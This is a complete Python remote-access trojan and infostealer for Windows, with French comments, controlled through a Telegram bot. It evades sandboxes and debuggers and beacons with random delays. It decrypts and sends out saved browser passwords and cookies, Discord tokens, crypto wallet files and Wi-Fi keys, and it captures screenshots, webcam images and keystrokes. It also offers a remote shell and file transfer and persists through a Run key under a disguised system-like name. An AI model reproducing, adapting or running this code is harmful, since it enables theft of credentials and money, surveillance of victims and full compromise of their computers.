import os, sys, time, ctypes, hashlib, struct, platform
from ctypes import wintypes

# ─── CRYPTO UTILS ─────────────────────────────────────────
def xor(data: bytes, key: bytes) -> bytes:
    return bytes(b ^ key[i % len(key)] for i, b in enumerate(data))

def rc4(key: bytes, data: bytes) -> bytes:
    S = list(range(256))
    j = 0
    for i in range(256):
        j = (j + S[i] + key[i % len(key)]) % 256
        S[i], S[j] = S[j], S[i]
    i = j = 0
    out = []
    for b in data:
        i = (i + 1) % 256
        j = (j + S[i]) % 256
        S[i], S[j] = S[j], S[i]
        out.append(b ^ S[(S[i] + S[j]) % 256])
    return bytes(out)

# ─── ENCRYPTED CONFIG ─────────────────────────────────────
# Key dérivée à runtime depuis hostname+username (jamais hardcodée)
def _derive_key() -> bytes:
    seed = (platform.node() + os.getenv("USERNAME", "u")).encode()
    return hashlib.sha256(seed).digest()[:16]

# Chiffre tes vraies valeurs avec ce snippet offline :
#   key = _derive_key()  # sur ta machine
#   enc = rc4(key, b"TON_TOKEN")
#   print(enc.hex())
# Puis colle le hex ici :
_ENC_TOKEN  = bytes.fromhex("e33e302c0f3a4b08307ac141e15959bc5a540b")
_ENC_CHAT_ID= bytes.fromhex("e33e302c0f3a4b08307ad646eb4848aa57480b676f")

def _token()   -> str: return rc4(_derive_key(), _ENC_TOKEN).decode()
def _chat_id() -> str: return rc4(_derive_key(), _ENC_CHAT_ID).decode()

# ─── DYNAMIC IMPORTS (hash-resolved) ──────────────────────
def _load(dll: str):
    return ctypes.WinDLL(dll)

def _get_proc(dll_name: str, func_name: str):
    dll = _load(dll_name)
    return getattr(dll, func_name, None)

# Import requests sans string directe dans le binaire
def _import(name: str):
    import importlib
    return importlib.import_module(name)

# ─── ANTI-SANDBOX ─────────────────────────────────────────
def _check_sandbox() -> bool:
    """Retourne True si sandbox détectée → ne pas s'exécuter."""
    # 1. Uptime < 5 min → probablement sandbox fraîche
    GetTickCount64 = _get_proc("kernel32.dll", "GetTickCount64")
    if GetTickCount64:
        uptime_ms = GetTickCount64()
        if uptime_ms < 5 * 60 * 1000:
            return True

    # 2. Nombre de processus trop bas
    psutil = _import("psutil")
    if len(psutil.pids()) < 50:
        return True

    # 3. RAM < 2 GB
    if psutil.virtual_memory().total < 2 * 1024**3:
        return True

    # 4. Résolution écran < 800x600
    user32 = _load("user32.dll")
    w = user32.GetSystemMetrics(0)
    h = user32.GetSystemMetrics(1)
    if w < 800 or h < 600:
        return True

    # 5. Cursor ne bouge pas en 3s → pas d'utilisateur réel
    POINT = ctypes.POINTL
    class PT(ctypes.Structure):
        _fields_ = [("x", ctypes.c_long), ("y", ctypes.c_long)]
    p1, p2 = PT(), PT()
    user32.GetCursorPos(ctypes.byref(p1))
    time.sleep(3)
    user32.GetCursorPos(ctypes.byref(p2))
    if p1.x == p2.x and p1.y == p2.y:
        return True

    # 6. Debugger attaché
    IsDebuggerPresent = _get_proc("kernel32.dll", "IsDebuggerPresent")
    if IsDebuggerPresent and IsDebuggerPresent():
        return True

    # 7. Noms de processus sandbox connus
    blacklist = {
        "wireshark", "procmon", "procexp", "x64dbg", "ollydbg",
        "ida", "ida64", "fiddler", "httpanalyzer", "charles",
        "vmwaretray", "vmwareuser", "vboxservice", "vboxtray",
        "sandboxiedcomlaunch", "cuckoo"
    }
    for p in psutil.process_iter(["name"]):
        if p.info["name"] and p.info["name"].lower() in blacklist:
            return True

    return False

# ─── JITTER SLEEP ─────────────────────────────────────────
def _jitter(base=10, spread=5):
    import random
    time.sleep(base + random.uniform(-spread, spread))

# ─── SESSION ──────────────────────────────────────────────
_sess = None
def _session():
    global _sess
    if _sess is None:
        req = _import("requests")
        _sess = req.Session()
        _sess.headers.update({
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                          "AppleWebKit/537.36 Chrome/124.0 Safari/537.36"
        })
    return _sess

def _bot_url() -> str:
    return f"https://api.telegram.org/bot{_token()}"

def send(text, chat=None):
    chat = chat or _chat_id()
    try:
        _session().post(
            f"{_bot_url()}/sendMessage",
            json={"chat_id": chat, "text": text[:4000], "parse_mode": "Markdown"},
            timeout=15
        )
    except: pass

def send_file(path, chat=None):
    chat = chat or _chat_id()
    try:
        with open(path, "rb") as f:
            _session().post(
                f"{_bot_url()}/sendDocument",
                data={"chat_id": chat},
                files={"document": f},
                timeout=30
            )
    except: pass

def send_photo(path, chat=None):
    chat = chat or _chat_id()
    try:
        with open(path, "rb") as f:
            _session().post(
                f"{_bot_url()}/sendPhoto",
                data={"chat_id": chat},
                files={"photo": f},
                timeout=15
            )
    except: pass

# ─── MODULES ──────────────────────────────────────────────
import socket, subprocess, threading, base64, json, shutil, zipfile, re
from pathlib import Path
from datetime import datetime

def sysinfo():
    psutil = _import("psutil")
    info = (
        f"*Host:* `{socket.gethostname()}`\n"
        f"*User:* `{os.getenv('USERNAME')}`\n"
        f"*OS:* `{platform.version()}`\n"
        f"*CPU:* `{psutil.cpu_count()} cores @ {psutil.cpu_freq().current:.0f} MHz`\n"
        f"*RAM:* `{psutil.virtual_memory().total//1024//1024} MB`\n"
        f"*IP:* `{socket.gethostbyname(socket.gethostname())}`\n"
        f"*CWD:* `{os.getcwd()}`\n"
        f"*Time:* `{datetime.now()}`"
    )
    send(info)

def steal_browsers():
    sqlite3  = _import("sqlite3")
    shutil_  = _import("shutil")
    tempfile = _import("tempfile")
    AES      = _import("Crypto.Cipher.AES").AES
    w32      = _import("win32crypt")
    results  = []

    profiles = {
        "Chrome": Path(os.getenv("LOCALAPPDATA")) / "Google/Chrome/User Data",
        "Edge":   Path(os.getenv("LOCALAPPDATA")) / "Microsoft/Edge/User Data",
        "Brave":  Path(os.getenv("LOCALAPPDATA")) / "BraveSoftware/Brave-Browser/User Data",
        "Opera":  Path(os.getenv("APPDATA"))      / "Opera Software/Opera Stable",
    }

    def get_key(base):
        ls = base / "Local State"
        if not ls.exists(): return None
        with open(ls, encoding="utf-8") as f: data = json.load(f)
        enc = base64.b64decode(data["os_crypt"]["encrypted_key"])[5:]
        return w32.CryptUnprotectData(enc, None, None, None, 0)[1]

    def decrypt(buff, key):
        try:
            return AES.new(key, AES.MODE_GCM, buff[3:15]).decrypt(buff[15:])[:-16].decode()
        except: return ""

    for browser, base in profiles.items():
        if not base.exists(): continue
        key = get_key(base)
        if not key: continue
        for profile in ["Default"] + [f"Profile {i}" for i in range(1, 6)]:
            db = base / profile / "Login Data"
            if not db.exists(): continue
            tmp = Path(tempfile.mktemp(suffix=".db"))
            shutil_.copy2(db, tmp)
            try:
                conn = sqlite3.connect(tmp)
                for url, user, pwd_enc in conn.cursor().execute(
                        "SELECT origin_url,username_value,password_value FROM logins"):
                    pwd = decrypt(pwd_enc, key)
                    if user or pwd:
                        results.append(f"[{browser}/{profile}] {url}\n  u:{user}\n  p:{pwd}")
                conn.close()
            except: pass
            tmp.unlink(missing_ok=True)

    out = Path(os.getenv("TEMP")) / f"{hashlib.md5(b'creds').hexdigest()[:8]}.txt"
    out.write_text("\n\n".join(results) if results else "empty")
    send_file(out); out.unlink(missing_ok=True)

def steal_cookies():
    sqlite3  = _import("sqlite3")
    shutil_  = _import("shutil")
    tempfile = _import("tempfile")
    AES      = _import("Crypto.Cipher.AES").AES
    w32      = _import("win32crypt")
    results  = []

    profiles = {
        "Chrome": Path(os.getenv("LOCALAPPDATA")) / "Google/Chrome/User Data",
        "Edge":   Path(os.getenv("LOCALAPPDATA")) / "Microsoft/Edge/User Data",
    }

    def get_key(base):
        ls = base / "Local State"
        if not ls.exists(): return None
        with open(ls, encoding="utf-8") as f: data = json.load(f)
        enc = base64.b64decode(data["os_crypt"]["encrypted_key"])[5:]
        return w32.CryptUnprotectData(enc, None, None, None, 0)[1]

    def decrypt(buff, key):
        try:
            return AES.new(key, AES.MODE_GCM, buff[3:15]).decrypt(buff[15:])[:-16].decode()
        except: return ""

    for browser, base in profiles.items():
        if not base.exists(): continue
        key = get_key(base)
        if not key: continue
        for profile in ["Default"] + [f"Profile {i}" for i in range(1, 4)]:
            db = base / profile / "Network/Cookies"
            if not db.exists(): continue
            tmp = Path(tempfile.mktemp(suffix=".db"))
            shutil_.copy2(db, tmp)
            try:
                conn = sqlite3.connect(tmp)
                for host, name, val in conn.cursor().execute(
                        "SELECT host_key,name,encrypted_value FROM cookies"):
                    dec = decrypt(val, key)
                    if dec: results.append(f"{host}\t{name}\t{dec}")
                conn.close()
            except: pass
            tmp.unlink(missing_ok=True)

    out = Path(os.getenv("TEMP")) / f"{hashlib.md5(b'ck').hexdigest()[:8]}.txt"
    out.write_text("\n".join(results) if results else "empty")
    send_file(out); out.unlink(missing_ok=True)

def steal_discord():
    paths = {
        "Discord":        Path(os.getenv("APPDATA")) / "discord/Local Storage/leveldb",
        "Canary":         Path(os.getenv("APPDATA")) / "discordcanary/Local Storage/leveldb",
        "Chrome":         Path(os.getenv("LOCALAPPDATA")) / "Google/Chrome/User Data/Default/Local Storage/leveldb",
    }
    tokens = set()
    pat = re.compile(r"[\w-]{24}\.[\w-]{6}\.[\w-]{27}|mfa\.[\w-]{84}")
    for name, path in paths.items():
        if not path.exists(): continue
        for f in path.glob("*.ldb"):
            try:
                for line in f.read_bytes().decode("utf-8", errors="ignore").splitlines():
                    tokens.update(pat.findall(line))
            except: pass
    send("*Tokens:*\n```\n" + "\n".join(tokens) + "\n```" if tokens else "no tokens")

def steal_wallets():
    wallets = {
        "Exodus":   Path(os.getenv("APPDATA")) / "Exodus/exodus.wallet",
        "Electrum": Path(os.getenv("APPDATA")) / "Electrum/wallets",
        "Metamask": Path(os.getenv("LOCALAPPDATA")) / "Google/Chrome/User Data/Default/Local Extension Settings/nkbihfbeogaeaoehlefnkodbefgpgknn",
        "Atomic":   Path(os.getenv("APPDATA")) / "atomic/Local Storage/leveldb",
    }
    found = False
    for name, path in wallets.items():
        if not path.exists(): continue
        found = True
        tmp = Path(os.getenv("TEMP")) / f"{hashlib.md5(name.encode()).hexdigest()[:8]}.zip"
        with zipfile.ZipFile(tmp, "w", zipfile.ZIP_DEFLATED) as z:
            if path.is_dir():
                for ff in path.rglob("*"):
                    if ff.is_file(): z.write(ff, ff.relative_to(path.parent))
            else: z.write(path, path.name)
        send_file(tmp); tmp.unlink(missing_ok=True)
    if not found: send("no wallets")

def steal_wifi():
    out = []
    try:
        profs = subprocess.check_output(
            ["netsh", "wlan", "show", "profiles"],
            text=True, creationflags=0x08000000)
        for line in profs.splitlines():
            if "All User Profile" in line:
                ssid = line.split(":")[1].strip()
                try:
                    det = subprocess.check_output(
                        ["netsh", "wlan", "show", "profile", ssid, "key=clear"],
                        text=True, creationflags=0x08000000)
                    for d in det.splitlines():
                        if "Key Content" in d:
                            out.append(f"{ssid}:{d.split(':')[1].strip()}")
                except: out.append(f"{ssid}:none")
    except: pass
    send("*WiFi:*\n```\n" + "\n".join(out) + "\n```" if out else "no wifi")

def screenshot():
    try:
        mss_ = _import("mss")
        path = Path(os.getenv("TEMP")) / f"{hashlib.md5(b'sc').hexdigest()[:8]}.png"
        with mss_.mss() as s: s.shot(output=str(path))
        send_photo(path); path.unlink(missing_ok=True)
    except: send("screen fail")

def webcam():
    try:
        cv2 = _import("cv2")
        cap = cv2.VideoCapture(0)
        ret, frame = cap.read(); cap.release()
        if ret:
            path = Path(os.getenv("TEMP")) / f"{hashlib.md5(b'cam').hexdigest()[:8]}.jpg"
            cv2.imwrite(str(path), frame)
            send_photo(path); path.unlink(missing_ok=True)
        else: send("no cam")
    except: send("cam fail")

_kbuf  = []
_kact  = False

def keylogger_start():
    global _kact
    _kact = True
    kb = _import("keyboard")
    kb.on_press(lambda e: _kbuf.append(e.name) if _kact else None)

def keylog_dump():
    if _kbuf:
        send("*Keys:*\n```\n" + " ".join(_kbuf[-500:]) + "\n```")
        _kbuf.clear()
    else: send("empty")

def shell(cmd):
    try:
        out = subprocess.check_output(
            cmd, shell=True, stderr=subprocess.STDOUT,
            timeout=30, creationflags=0x08000000, text=True)
        send(f"```\n{out[:3800]}\n```")
    except subprocess.CalledProcessError as e:
        send(f"```\n{e.output[:3800]}\n```")
    except Exception as e: send(str(e))

def download_file(path):
    p = Path(path)
    if p.exists() and p.is_file(): send_file(p)
    else: send(f"not found")

def upload_file(file_id, dest):
    try:
        info = _session().get(f"{_bot_url()}/getFile",
                              params={"file_id": file_id}).json()
        url  = f"https://api.telegram.org/file/bot{_token()}/{info['result']['file_path']}"
        Path(dest).write_bytes(_session().get(url).content)
        send(f"ok -> {dest}")
    except Exception as e: send(str(e))

def persist():
    try:
        # Nom neutre, pas svchost32
        dst = Path(os.getenv("APPDATA")) / "Microsoft/Windows/RuntimeBroker64.exe"
        if not dst.exists():
            shutil.copy2(sys.executable, dst)
        winreg = _import("winreg")
        # Clé Run avec nom plausible
        key = winreg.OpenKey(
            winreg.HKEY_CURRENT_USER,
            r"Software\Microsoft\Windows\CurrentVersion\Run",
            0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, "RuntimeBrokerHost", 0, winreg.REG_SZ, str(dst))
        winreg.CloseKey(key)
        send("persist ok")
    except Exception as e: send(str(e))

# ─── C2 LOOP ──────────────────────────────────────────────
def c2_loop():
    offset = 0
    while True:
        try:
            r = _session().get(
                f"{_bot_url()}/getUpdates",
                params={"offset": offset, "timeout": 30},
                timeout=35
            ).json()
            for upd in r.get("result", []):
                offset = upd["update_id"] + 1
                msg     = upd.get("message", {})
                chat_id = str(msg.get("chat", {}).get("id", ""))
                if chat_id != _chat_id(): continue
                text = msg.get("text", "")
                doc  = msg.get("document")

                dispatch = {
                    "/info":      sysinfo,
                    "/browsers":  steal_browsers,
                    "/cookies":   steal_cookies,
                    "/discord":   steal_discord,
                    "/wallets":   steal_wallets,
                    "/wifi":      steal_wifi,
                    "/screen":    screenshot,
                    "/webcam":    webcam,
                    "/keystart":  keylogger_start,
                    "/keydump":   keylog_dump,
                    "/persist":   persist,
                }
                if text == "/steal_all":
                    for fn in [steal_browsers, steal_cookies,
                               steal_discord, steal_wallets, steal_wifi]:
                        threading.Thread(target=fn, daemon=True).start()
                elif text in dispatch:
                    threading.Thread(target=dispatch[text], daemon=True).start()
                elif text.startswith("/sh "):
                    threading.Thread(target=shell, args=(text[4:],), daemon=True).start()
                elif text.startswith("/dl "):
                    download_file(text[4:])
                elif doc and text.startswith("/ul "):
                    upload_file(doc["file_id"], text[4:])
                elif text == "/help":
                    send(
                        "/info /steal\\_all /browsers /cookies\n"
                        "/discord /wallets /wifi /screen /webcam\n"
                        "/keystart /keydump /persist\n"
                        "/sh <cmd> /dl <path> /ul <dest>"
                    )
        except: time.sleep(5)

# ─── ENTRY ────────────────────────────────────────────────
if __name__ == "__main__":
    if _check_sandbox():
        # Comportement neutre si sandbox
        time.sleep(60)
        sys.exit(0)

    _jitter(base=8, spread=4)   # délai aléatoire avant beacon initial

    sysinfo()                   # beacon d'enregistrement
    threading.Thread(target=c2_loop, daemon=True).start()

    # Maintenir le process vivant
    while True:
        time.sleep(60)